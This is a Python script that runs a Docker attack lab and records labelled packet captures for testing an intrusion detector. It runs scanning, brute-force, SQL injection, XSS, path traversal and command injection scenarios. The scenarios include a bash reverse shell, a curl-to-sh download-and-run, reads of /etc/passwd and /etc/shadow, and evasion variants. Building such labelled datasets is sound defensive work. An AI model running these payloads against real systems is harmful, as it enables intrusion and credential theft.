#!/usr/bin/env python3
"""
Run the SentryWatch attack lab and record a labelled capture.

Starts the lab, records every packet on the lab network, runs normal
traffic throughout, runs each attack scenario in turn and writes:

    <output-dir>/capture.pcap        everything the sensor saw
    <output-dir>/labels.csv          one row per attack episode (ground truth)
    <output-dir>/manifest.json       hosts, timing and tool versions
    <output-dir>/attack-output.txt   what each attack tool printed

Episode times are read from the lab's own clock, the same clock that
timestamps the captured packets, so labels and packets line up.

Usage:
    python lab/run_lab.py [--output-dir DIR] [--set {standard,holdout}]
                          [--only NAME ...] [--keep-running]

Needs Docker with Compose. Uses only the Python standard library.
"""

import argparse
import csv
import json
import os
import shlex
import subprocess
import sys
import time
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional

LAB_DIR = Path(__file__).resolve().parent
COMPOSE_FILE = LAB_DIR / "compose.yaml"
CAPTURES_DIR = LAB_DIR / "captures"

HOSTS = {
    # The Docker host's address on the lab network; it answers pings.
    "gateway": "172.28.0.1",
    "attacker": "172.28.0.10",
    "victim": "172.28.0.20",
    "benign": "172.28.0.30",
    "spare": "172.28.0.40",
}
VICTIM = HOSTS["victim"]
WEB = f"http://{VICTIM}:8080"

LEAD_IN_SECONDS = 60  # normal traffic only, before the first attack
GAP_SECONDS = 15  # normal traffic only, between attacks
TAIL_SECONDS = 60  # normal traffic only, after the last attack
# Each attack is stopped inside the container after this long. The
# host-side timeout is only a backstop: on Windows, stopping the
# `docker compose` client doesn't stop the process it starts.
ATTACK_TIMEOUT_SECONDS = 240
HOST_TIMEOUT_SECONDS = ATTACK_TIMEOUT_SECONDS + 60

LABEL_FIELDS = [
    "episode_id",
    "name",
    "attck_ids",
    "src_ip",
    "start_ts",
    "end_ts",
    "exit_code",
    "evasion",
    "description",
]


@dataclass(frozen=True)
class Scenario:
    """
    One attack the lab runs from the attacker host.

    Attributes:
        name: Short identifier, used in labels and --only
        attck_ids: MITRE ATT&CK technique IDs, separated by ";"
        command: Shell command run inside the attacker container
        description: What the attack does, in plain words
        evasion: How the attack tries to avoid detection, if it does
    """

    name: str
    attck_ids: str
    command: str
    description: str
    evasion: str = ""


def _get(path: str, *params: str) -> str:
    """A curl GET with URL-encoded query parameters, as a browser sends them."""
    encoded = " ".join(f"--data-urlencode {shlex.quote(p)}" for p in params)
    return f"curl -s -o /dev/null --max-time 10 --get {encoded} {WEB}{path}"


SCENARIOS = [
    Scenario(
        name="port_scan_fast",
        attck_ids="T1046",
        command=f"nmap -sS -Pn -n -T4 --top-ports 1000 {VICTIM}",
        description="SYN scan of the 1,000 most common ports",
    ),
    Scenario(
        name="service_scan",
        attck_ids="T1046",
        command=f"nmap -sV -Pn -n -p 21,22,8080 {VICTIM}",
        description="Service and version detection on the open ports",
    ),
    Scenario(
        name="port_scan_slow",
        attck_ids="T1046",
        command=(
            f"nmap -sS -Pn -n --scan-delay 6s "
            f"-p 21,22,23,25,80,110,143,443,445,3389 {VICTIM}"
        ),
        description="SYN scan of 10 ports, one probe every 6 seconds",
        evasion="low and slow: stays under per-second rate thresholds",
    ),
    Scenario(
        name="host_sweep_icmp",
        attck_ids="T1018",
        command="nmap -sn -PE -n --send-ip 172.28.0.0/24",
        description="ICMP echo sweep of the whole lab subnet",
    ),
    Scenario(
        name="host_sweep_arp",
        attck_ids="T1018",
        command="nmap -sn -PR -n 172.28.0.0/24",
        description="ARP sweep of the whole lab subnet",
        evasion="ARP only: no IP packets for an IP-based IDS to inspect",
    ),
    Scenario(
        name="ssh_bruteforce",
        attck_ids="T1110.001",
        command=f"hydra -l labuser -P /lab/passwords.txt -t 4 -I ssh://{VICTIM}",
        description="Password guessing against SSH, 40 passwords, 4 threads",
    ),
    Scenario(
        name="ftp_bruteforce",
        attck_ids="T1110.001",
        command=f"hydra -l labuser -P /lab/passwords.txt -t 4 -I ftp://{VICTIM}",
        description="Password guessing against FTP, 40 passwords, 4 threads",
    ),
    Scenario(
        name="web_login_bruteforce",
        attck_ids="T1110.001",
        command=(
            "hydra -l admin -P /lab/passwords.txt -t 4 -I -s 8080 "
            f"{VICTIM} http-post-form "
            "'/login:username=^USER^&password=^PASS^:Invalid username'"
        ),
        description="Password guessing against the web login form",
    ),
    Scenario(
        name="sql_injection",
        attck_ids="T1190",
        command=(
            "timeout 150 sqlmap --batch --flush-session --level 1 --risk 1 "
            f"--technique BEU -u '{WEB}/search?q=pasta'"
        ),
        description="Automated SQL injection probing of the search box",
    ),
    Scenario(
        name="xss",
        attck_ids="T1190",
        command=" && ".join(
            _get("/search", f"q={payload}")
            for payload in (
                "<script>alert(1)</script>",
                '"><img src=x onerror=alert(document.cookie)>',
                "<svg/onload=alert(1)>",
                "javascript:alert(1)",
            )
        ),
        description="Cross-site scripting payloads in the search box",
    ),
    Scenario(
        name="directory_traversal",
        attck_ids="T1190",
        command=" && ".join(
            [
                f"curl -s -o /dev/null --max-time 10 --path-as-is "
                f"{WEB}/static/../../../../etc/passwd",
                f"curl -s -o /dev/null --max-time 10 "
                f"'{WEB}/download?file=..%2f..%2f..%2fetc%2fshadow'",
                _get("/download", "file=../../../../etc/passwd"),
            ]
        ),
        description="Path traversal attempts to read system files",
    ),
    Scenario(
        name="command_injection",
        attck_ids="T1190;T1059.004",
        command=" && ".join(
            _get("/ping", f"host={payload}")
            for payload in (
                "127.0.0.1; cat /etc/passwd",
                "127.0.0.1 | whoami",
                "$(id)",
                "127.0.0.1 && bash -i >& /dev/tcp/172.28.0.10/4444 0>&1",
            )
        ),
        description="Shell command injection, including a reverse-shell attempt",
    ),
]

# Variants of the standard attacks, recorded once and kept aside so that
# detection thresholds tuned on the standard recording can be checked on
# traffic they were not tuned on.
HOLDOUT_SCENARIOS = [
    Scenario(
        name="port_scan_connect",
        attck_ids="T1046",
        command=f"nmap -sT -Pn -n -T3 --top-ports 200 {VICTIM}",
        description="Full TCP connect scan of the 200 most common ports",
    ),
    Scenario(
        name="port_scan_range",
        attck_ids="T1046",
        command=f"nmap -sS -Pn -n --max-rate 100 -p 1-1024 {VICTIM}",
        description="SYN scan of ports 1 to 1024 at up to 100 probes per second",
    ),
    Scenario(
        name="port_scan_slow_20",
        attck_ids="T1046",
        command=(
            f"nmap -sS -Pn -n --scan-delay 3s "
            f"-p 21,22,23,25,53,80,110,111,135,139,143,443,445,993,995,"
            f"1723,3306,3389,5900,8080 {VICTIM}"
        ),
        description="SYN scan of 20 ports, one probe every 3 seconds",
        evasion="low and slow: stays under per-second rate thresholds",
    ),
    Scenario(
        name="host_sweep_tcp",
        attck_ids="T1018",
        command="nmap -sn -PS22,80,443 -n --send-ip 172.28.0.0/24",
        description="TCP SYN sweep of the whole lab subnet on ports 22, 80, 443",
    ),
    Scenario(
        name="ssh_bruteforce_2_threads",
        attck_ids="T1110.001",
        command=(
            "head -25 /lab/passwords.txt > /tmp/short.txt && "
            f"hydra -l labuser -P /tmp/short.txt -t 2 -I ssh://{VICTIM}"
        ),
        description="Password guessing against SSH, 25 passwords, 2 threads",
    ),
    Scenario(
        name="ftp_bruteforce_8_threads",
        attck_ids="T1110.001",
        command=f"hydra -l labuser -P /lab/passwords.txt -t 8 -I ftp://{VICTIM}",
        description="Password guessing against FTP, 40 passwords, 8 threads",
    ),
]

# Web attacks with different payloads, encodings and evasions from the
# standard set, recorded before content rules are changed and kept aside to
# check the new patterns on attacks they weren't written against.
HOLDOUT_WEB_SCENARIOS = [
    Scenario(
        name="sql_injection_tampered",
        attck_ids="T1190",
        command=(
            "timeout 150 sqlmap --batch --flush-session --level 2 --risk 1 "
            "--technique BU --tamper space2comment,between "
            f"-u '{WEB}/search?q=soup'"
        ),
        description="sqlmap with tamper scripts that rewrite spaces and comparisons",
        evasion="tamper scripts: /**/ for spaces, BETWEEN for comparisons",
    ),
    Scenario(
        name="sql_injection_manual",
        attck_ids="T1190",
        command=" && ".join(
            _get("/search", f"q={payload}")
            for payload in (
                "1' OR 'a'='a",
                "x' UNION ALL SELECT NULL,NULL-- -",
                "1; DROP TABLE users--",
                "1' AND SLEEP(5)-- -",
            )
        ),
        description="Hand-written SQL injection: tautology, UNION, stacked and time-based",
    ),
    Scenario(
        name="xss_variants",
        attck_ids="T1190",
        command=" && ".join(
            _get("/search", f"q={payload}")
            for payload in (
                "<ScRiPt>alert(1)</sCrIpT>",
                "<body onload=alert(1)>",
                "<a href=javascript:alert(1)>x</a>",
                "%3Cscript%3Ealert(1)%3C/script%3E",
            )
        ),
        description="XSS with mixed case, event handlers, javascript: links, double encoding",
        evasion="mixed case and double URL encoding",
    ),
    Scenario(
        name="directory_traversal_variants",
        attck_ids="T1190",
        command=" && ".join(
            _get("/download", f"file={payload}")
            for payload in (
                "....//....//....//etc/passwd",
                "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
                "..%5c..%5cwindows%5cwin.ini",
            )
        ),
        description="Path traversal with doubled dots, double encoding and backslashes",
        evasion="double URL encoding and Windows separators",
    ),
    Scenario(
        name="command_injection_variants",
        attck_ids="T1190;T1059.004",
        command=" && ".join(
            _get("/ping", f"host={payload}")
            for payload in (
                "127.0.0.1\nid",
                "127.0.0.1;${IFS}cat${IFS}/etc/passwd",
                "`whoami`",
                "$(curl http://172.28.0.10/x.sh|sh)",
            )
        ),
        description="Command injection with newlines, $IFS, backticks and a download-and-run",
        evasion="$IFS instead of spaces, newline separator",
    ),
]

# SQL injection kept aside to check changes to the SQL injection rule:
# sqlmap techniques, evasions and an injection point the other sets don't use,
# and hand-written payloads in structures the other sets don't use.
HOLDOUT_SQLI_SCENARIOS = [
    Scenario(
        name="sqlmap_error_and_time",
        attck_ids="T1190",
        command=(
            "timeout 150 sqlmap --batch --flush-session --level 3 --risk 2 "
            f"--technique ET -u '{WEB}/search?q=salmon'"
        ),
        description="sqlmap error-based and time-based tests at a deeper level",
    ),
    Scenario(
        name="sqlmap_randomcase_charencode",
        attck_ids="T1190",
        command=(
            "timeout 150 sqlmap --batch --flush-session --level 2 --risk 1 "
            "--technique BU --tamper randomcase,charencode "
            f"-u '{WEB}/search?q=curry'"
        ),
        description="sqlmap with random keyword case and every character URL-encoded",
        evasion="random case, full character encoding",
    ),
    Scenario(
        name="sqlmap_login_form",
        attck_ids="T1190",
        command=(
            "timeout 150 sqlmap --batch --flush-session --level 1 --risk 1 "
            f"--technique BU --data 'username=admin&password=secret' -u '{WEB}/login'"
        ),
        description="sqlmap against the login form's POST body",
        evasion="payload in the request body, which may arrive in a later packet",
    ),
    Scenario(
        name="sql_injection_manual_2",
        attck_ids="T1190",
        command=" && ".join(
            _get("/search", f"q={payload}")
            for payload in (
                "') OR ('1'='1",
                "1 ORDER BY 3--",
                "admin'/*",
                "1' || '1'='1",
                "1 HAVING 1=1--",
                "' OR 1 IN (SELECT 1)--",
                "1 AND ASCII(SUBSTRING(user(),1,1))>64",
                "1;SELECT pg_sleep(5)",
            )
        ),
        description="Hand-written injection in structures the other sets don't use",
    ),
]

# SSH password guessing kept aside to check changes to the brute-force
# detector: other thread counts, a password spray, the OpenSSH client instead
# of hydra's libssh, and guessing slowed down on purpose.
HOLDOUT_SSH_SCENARIOS = [
    Scenario(
        name="ssh_bruteforce_1_thread",
        attck_ids="T1110.001",
        command=f"hydra -l labuser -P /lab/passwords.txt -t 1 -I ssh://{VICTIM}",
        description="Password guessing against SSH, 40 passwords, one connection at a time",
    ),
    Scenario(
        name="ssh_password_spray",
        attck_ids="T1110.003",
        command=(
            "printf 'admin\\nroot\\nlabuser\\noracle\\npostgres\\ndeploy\\nbackup\\ntest\\n' "
            "> /tmp/users.txt && head -3 /lab/passwords.txt > /tmp/spray.txt && "
            f"hydra -L /tmp/users.txt -P /tmp/spray.txt -t 4 -I ssh://{VICTIM}"
        ),
        description="Three common passwords tried against eight user names over SSH",
    ),
    Scenario(
        name="ssh_guessing_openssh_client",
        attck_ids="T1110.001",
        command=(
            "for p in $(head -20 /lab/passwords.txt); do "
            'sshpass -p "$p" ssh -o StrictHostKeyChecking=no '
            "-o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "
            f"labuser@{VICTIM} true; done; true"
        ),
        description="20 passwords tried with the OpenSSH client, one per connection",
    ),
    Scenario(
        name="ssh_bruteforce_slow",
        attck_ids="T1110.001",
        command=(
            "head -15 /lab/passwords.txt > /tmp/slow.txt && "
            f"hydra -l labuser -P /tmp/slow.txt -c 7 -I ssh://{VICTIM}"
        ),
        description="15 passwords against SSH, waiting 7 seconds between attempts",
        evasion="low and slow: fewer than 10 attempts a minute",
    ),
]

# Checks automatic blocking (docs/RESPONSE.md): a scan with forged decoy
# source addresses, which must never get those addresses blocked, then
# attacks over real connections, which should get the attacker blocked.
SPOOFING_SCENARIOS = [
    Scenario(
        name="decoy_scan",
        attck_ids="T1046",
        command=(
            f"nmap -sS -Pn -n -D {HOSTS['benign']},{HOSTS['spare']} "
            f"--top-ports 200 {VICTIM}"
        ),
        description="SYN scan sent alongside identical scans forged from two lab hosts",
        evasion="decoy source addresses: the office client's and the spare host's",
    ),
    Scenario(
        name="sql_injection_after_decoys",
        attck_ids="T1190",
        command=" && ".join(
            _get("/search", f"q={payload}")
            for payload in ("1' OR 'a'='a", "x' UNION SELECT NULL--")
        ),
        description="SQL injection over real connections",
    ),
    Scenario(
        name="ftp_bruteforce_after_decoys",
        attck_ids="T1110.001",
        command=f"hydra -l labuser -P /lab/passwords.txt -t 4 -I ftp://{VICTIM}",
        description="Password guessing against FTP, 40 passwords, 4 threads",
    ),
]

SCENARIO_SETS = {
    "standard": SCENARIOS,
    "holdout": HOLDOUT_SCENARIOS,
    "holdout-web": HOLDOUT_WEB_SCENARIOS,
    "holdout-sqli": HOLDOUT_SQLI_SCENARIOS,
    "holdout-ssh": HOLDOUT_SSH_SCENARIOS,
    "spoofing": SPOOFING_SCENARIOS,
}

# Which harmless look-alikes (searches, SSH use) the office client adds in each set.
SEARCH_SETS = {
    "standard": "standard",
    "holdout": "holdout",
    "holdout-web": "holdout",
    "holdout-sqli": "holdout-sqli",
    "holdout-ssh": "holdout-ssh",
    "spoofing": "standard",
}


class LabError(RuntimeError):
    """A lab step failed in a way that makes the recording unusable."""


def compose(*args: str, check: bool = True, timeout: Optional[float] = None) -> str:
    """Run `docker compose` for the lab and return its stdout."""
    command = ["docker", "compose", "-f", str(COMPOSE_FILE), *args]
    # Stop Git Bash on Windows rewriting container paths such as /lab/...
    env = {**os.environ, "MSYS_NO_PATHCONV": "1"}
    result = subprocess.run(
        command, capture_output=True, text=True, timeout=timeout, env=env
    )
    if check and result.returncode != 0:
        raise LabError(
            f"'{' '.join(command[4:])}' failed ({result.returncode}): "
            f"{result.stderr.strip()}"
        )
    return result.stdout


def timed_command(command: str, timeout_seconds: int = ATTACK_TIMEOUT_SECONDS) -> str:
    """
    Wrap a command to print the lab clock before and its exit code after.

    The command is stopped after timeout_seconds; exit code 124 means it was.
    """
    quoted = command.replace("'", "'\\''")
    return (
        "date +%s.%N; "
        f"timeout {timeout_seconds} sh -c '{quoted}' > /tmp/attack.out 2>&1; code=$?; "
        "date +%s.%N; echo \"$code\"; cat /tmp/attack.out"
    )


def parse_timed_output(text: str) -> tuple[float, float, int, str]:
    """
    Read the output of a timed_command.

    Returns:
        tuple: (start time, end time, exit code, the command's own output)

    Raises:
        LabError: If the output doesn't have the expected shape
    """
    lines = text.splitlines()
    try:
        start, end, code = float(lines[0]), float(lines[1]), int(lines[2])
    except (IndexError, ValueError) as e:
        raise LabError(f"unexpected timed output: {text[:200]!r}") from e
    return start, end, code, "\n".join(lines[3:])


def lab_time() -> float:
    """The lab's clock, which also timestamps captured packets."""
    return float(compose("exec", "-T", "sensor", "date", "+%s.%N").strip())


def wait_for_victim(timeout_seconds: float = 60) -> None:
    deadline = time.monotonic() + timeout_seconds
    probe = f"curl -sf --max-time 2 {WEB}/health && nc -z -w 2 {VICTIM} 21"
    while time.monotonic() < deadline:
        result = compose("exec", "-T", "attacker", "sh", "-c", probe, check=False)
        if result.strip().startswith("ok"):
            return
        time.sleep(2)
    raise LabError("victim services did not come up in time")


def tool_versions() -> dict[str, str]:
    checks = {
        "nmap": "nmap --version | head -1",
        "hydra": "hydra -h 2>&1 | head -1 | cut -d ' ' -f 1-2",
        "sqlmap": "sqlmap --version 2>/dev/null | head -1",
        "tcpdump": "tcpdump --version 2>&1 | head -1",
    }
    return {
        tool: compose("exec", "-T", "attacker", "sh", "-c", check, check=False).strip()
        for tool, check in checks.items()
    }


def write_labels(path: Path, rows: list[dict]) -> None:
    with open(path, "w", newline="", encoding="utf-8") as stream:
        writer = csv.DictWriter(stream, fieldnames=LABEL_FIELDS, lineterminator="\n")
        writer.writeheader()
        writer.writerows(rows)


def run_scenario(episode_id: int, scenario: Scenario, log: list[str]) -> dict:
    print(f"[{episode_id:2}] {scenario.name}: {scenario.description}", flush=True)
    output = compose(
        "exec",
        "-T",
        "attacker",
        "sh",
        "-c",
        timed_command(scenario.command),
        timeout=HOST_TIMEOUT_SECONDS,
    )
    start, end, code, tool_output = parse_timed_output(output)
    print(f"     {end - start:.1f}s, exit code {code}", flush=True)
    log.append(f"### [{episode_id}] {scenario.name} (exit {code})\n$ {scenario.command}")
    log.append(tool_output.strip() + "\n")
    return {
        "episode_id": episode_id,
        "name": scenario.name,
        "attck_ids": scenario.attck_ids,
        "src_ip": HOSTS["attacker"],
        "start_ts": f"{start:.6f}",
        "end_ts": f"{end:.6f}",
        "exit_code": code,
        "evasion": scenario.evasion,
        "description": scenario.description,
    }


def record(output_dir: Path, scenarios: list[Scenario], scenario_set: str) -> None:
    output_dir.mkdir(parents=True, exist_ok=False)
    container_dir = f"/captures/{output_dir.relative_to(CAPTURES_DIR).as_posix()}"

    print("Starting lab...", flush=True)
    compose("up", "-d", "--build", "--wait", timeout=900)
    wait_for_victim()

    compose(
        "exec", "-d", "sensor", "tcpdump", "-i", "br-sentrylab", "-n", "-s", "0",
        "-Z", "root", "-w", f"{container_dir}/capture.pcap",
    )
    time.sleep(2)  # let tcpdump open the interface before traffic starts
    started = lab_time()
    search_set = SEARCH_SETS[scenario_set]
    compose(
        "exec", "-d", "-e", f"SEARCH_SET={search_set}", "benign",
        "bash", "/lab/scripts/benign.sh",
    )

    rows: list[dict] = []
    log: list[str] = []
    try:
        print(f"Normal traffic only for {LEAD_IN_SECONDS}s...", flush=True)
        time.sleep(LEAD_IN_SECONDS)
        for episode_id, scenario in enumerate(scenarios, start=1):
            rows.append(run_scenario(episode_id, scenario, log))
            time.sleep(GAP_SECONDS)
        print(f"Normal traffic only for {TAIL_SECONDS}s...", flush=True)
        time.sleep(TAIL_SECONDS)
    finally:
        compose("exec", "-T", "benign", "pkill", "-f", "benign.sh", check=False)
        finished = lab_time()
        compose("exec", "-T", "sensor", "pkill", "-INT", "tcpdump", check=False)
        time.sleep(2)  # let tcpdump flush the file

    write_labels(output_dir / "labels.csv", rows)
    (output_dir / "attack-output.txt").write_text("\n".join(log), encoding="utf-8")
    manifest = {
        "recorded_at": datetime.now(timezone.utc).isoformat(timespec="seconds"),
        "scenario_set": scenario_set,
        "lab_clock_start": started,
        "lab_clock_end": finished,
        "hosts": HOSTS,
        "benign_hosts": [HOSTS["benign"]],
        "attacker_hosts": [HOSTS["attacker"]],
        "tools": tool_versions(),
        "timing": {
            "lead_in_seconds": LEAD_IN_SECONDS,
            "gap_seconds": GAP_SECONDS,
            "tail_seconds": TAIL_SECONDS,
        },
    }
    (output_dir / "manifest.json").write_text(
        json.dumps(manifest, indent=2) + "\n", encoding="utf-8"
    )
    size_kb = (output_dir / "capture.pcap").stat().st_size / 1024
    print(f"Recorded {len(rows)} episodes, {size_kb:,.0f} KB, in {output_dir}")


def main(argv: Optional[list[str]] = None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.split("\n\n")[0])
    parser.add_argument(
        "--output-dir",
        type=Path,
        help="where to write the recording, inside lab/captures/ "
        "(default: lab/captures/run-<UTC time>)",
    )
    parser.add_argument(
        "--set",
        dest="scenario_set",
        choices=sorted(SCENARIO_SETS),
        default="standard",
        help="which attacks to run (default: %(default)s)",
    )
    parser.add_argument(
        "--only",
        nargs="+",
        metavar="NAME",
        choices=sorted({s.name for group in SCENARIO_SETS.values() for s in group}),
        help="run only these scenarios",
    )
    parser.add_argument(
        "--keep-running", action="store_true", help="leave the lab up afterwards"
    )
    args = parser.parse_args(argv)

    stamp = datetime.now(timezone.utc).strftime("%Y%m%d-%H%M%S")
    output_dir = (args.output_dir or CAPTURES_DIR / f"run-{stamp}").resolve()
    if CAPTURES_DIR.resolve() not in output_dir.parents:
        print(f"error: --output-dir must be inside {CAPTURES_DIR}", file=sys.stderr)
        return 2
    scenarios = [
        s for s in SCENARIO_SETS[args.scenario_set] if not args.only or s.name in args.only
    ]
    if not scenarios:
        print("error: --only names no attack in this --set", file=sys.stderr)
        return 2

    try:
        record(output_dir, scenarios, args.scenario_set)
    except (LabError, subprocess.TimeoutExpired) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1
    finally:
        if not args.keep_running:
            compose("down", "--timeout", "2", check=False)
    return 0


if __name__ == "__main__":
    sys.exit(main())
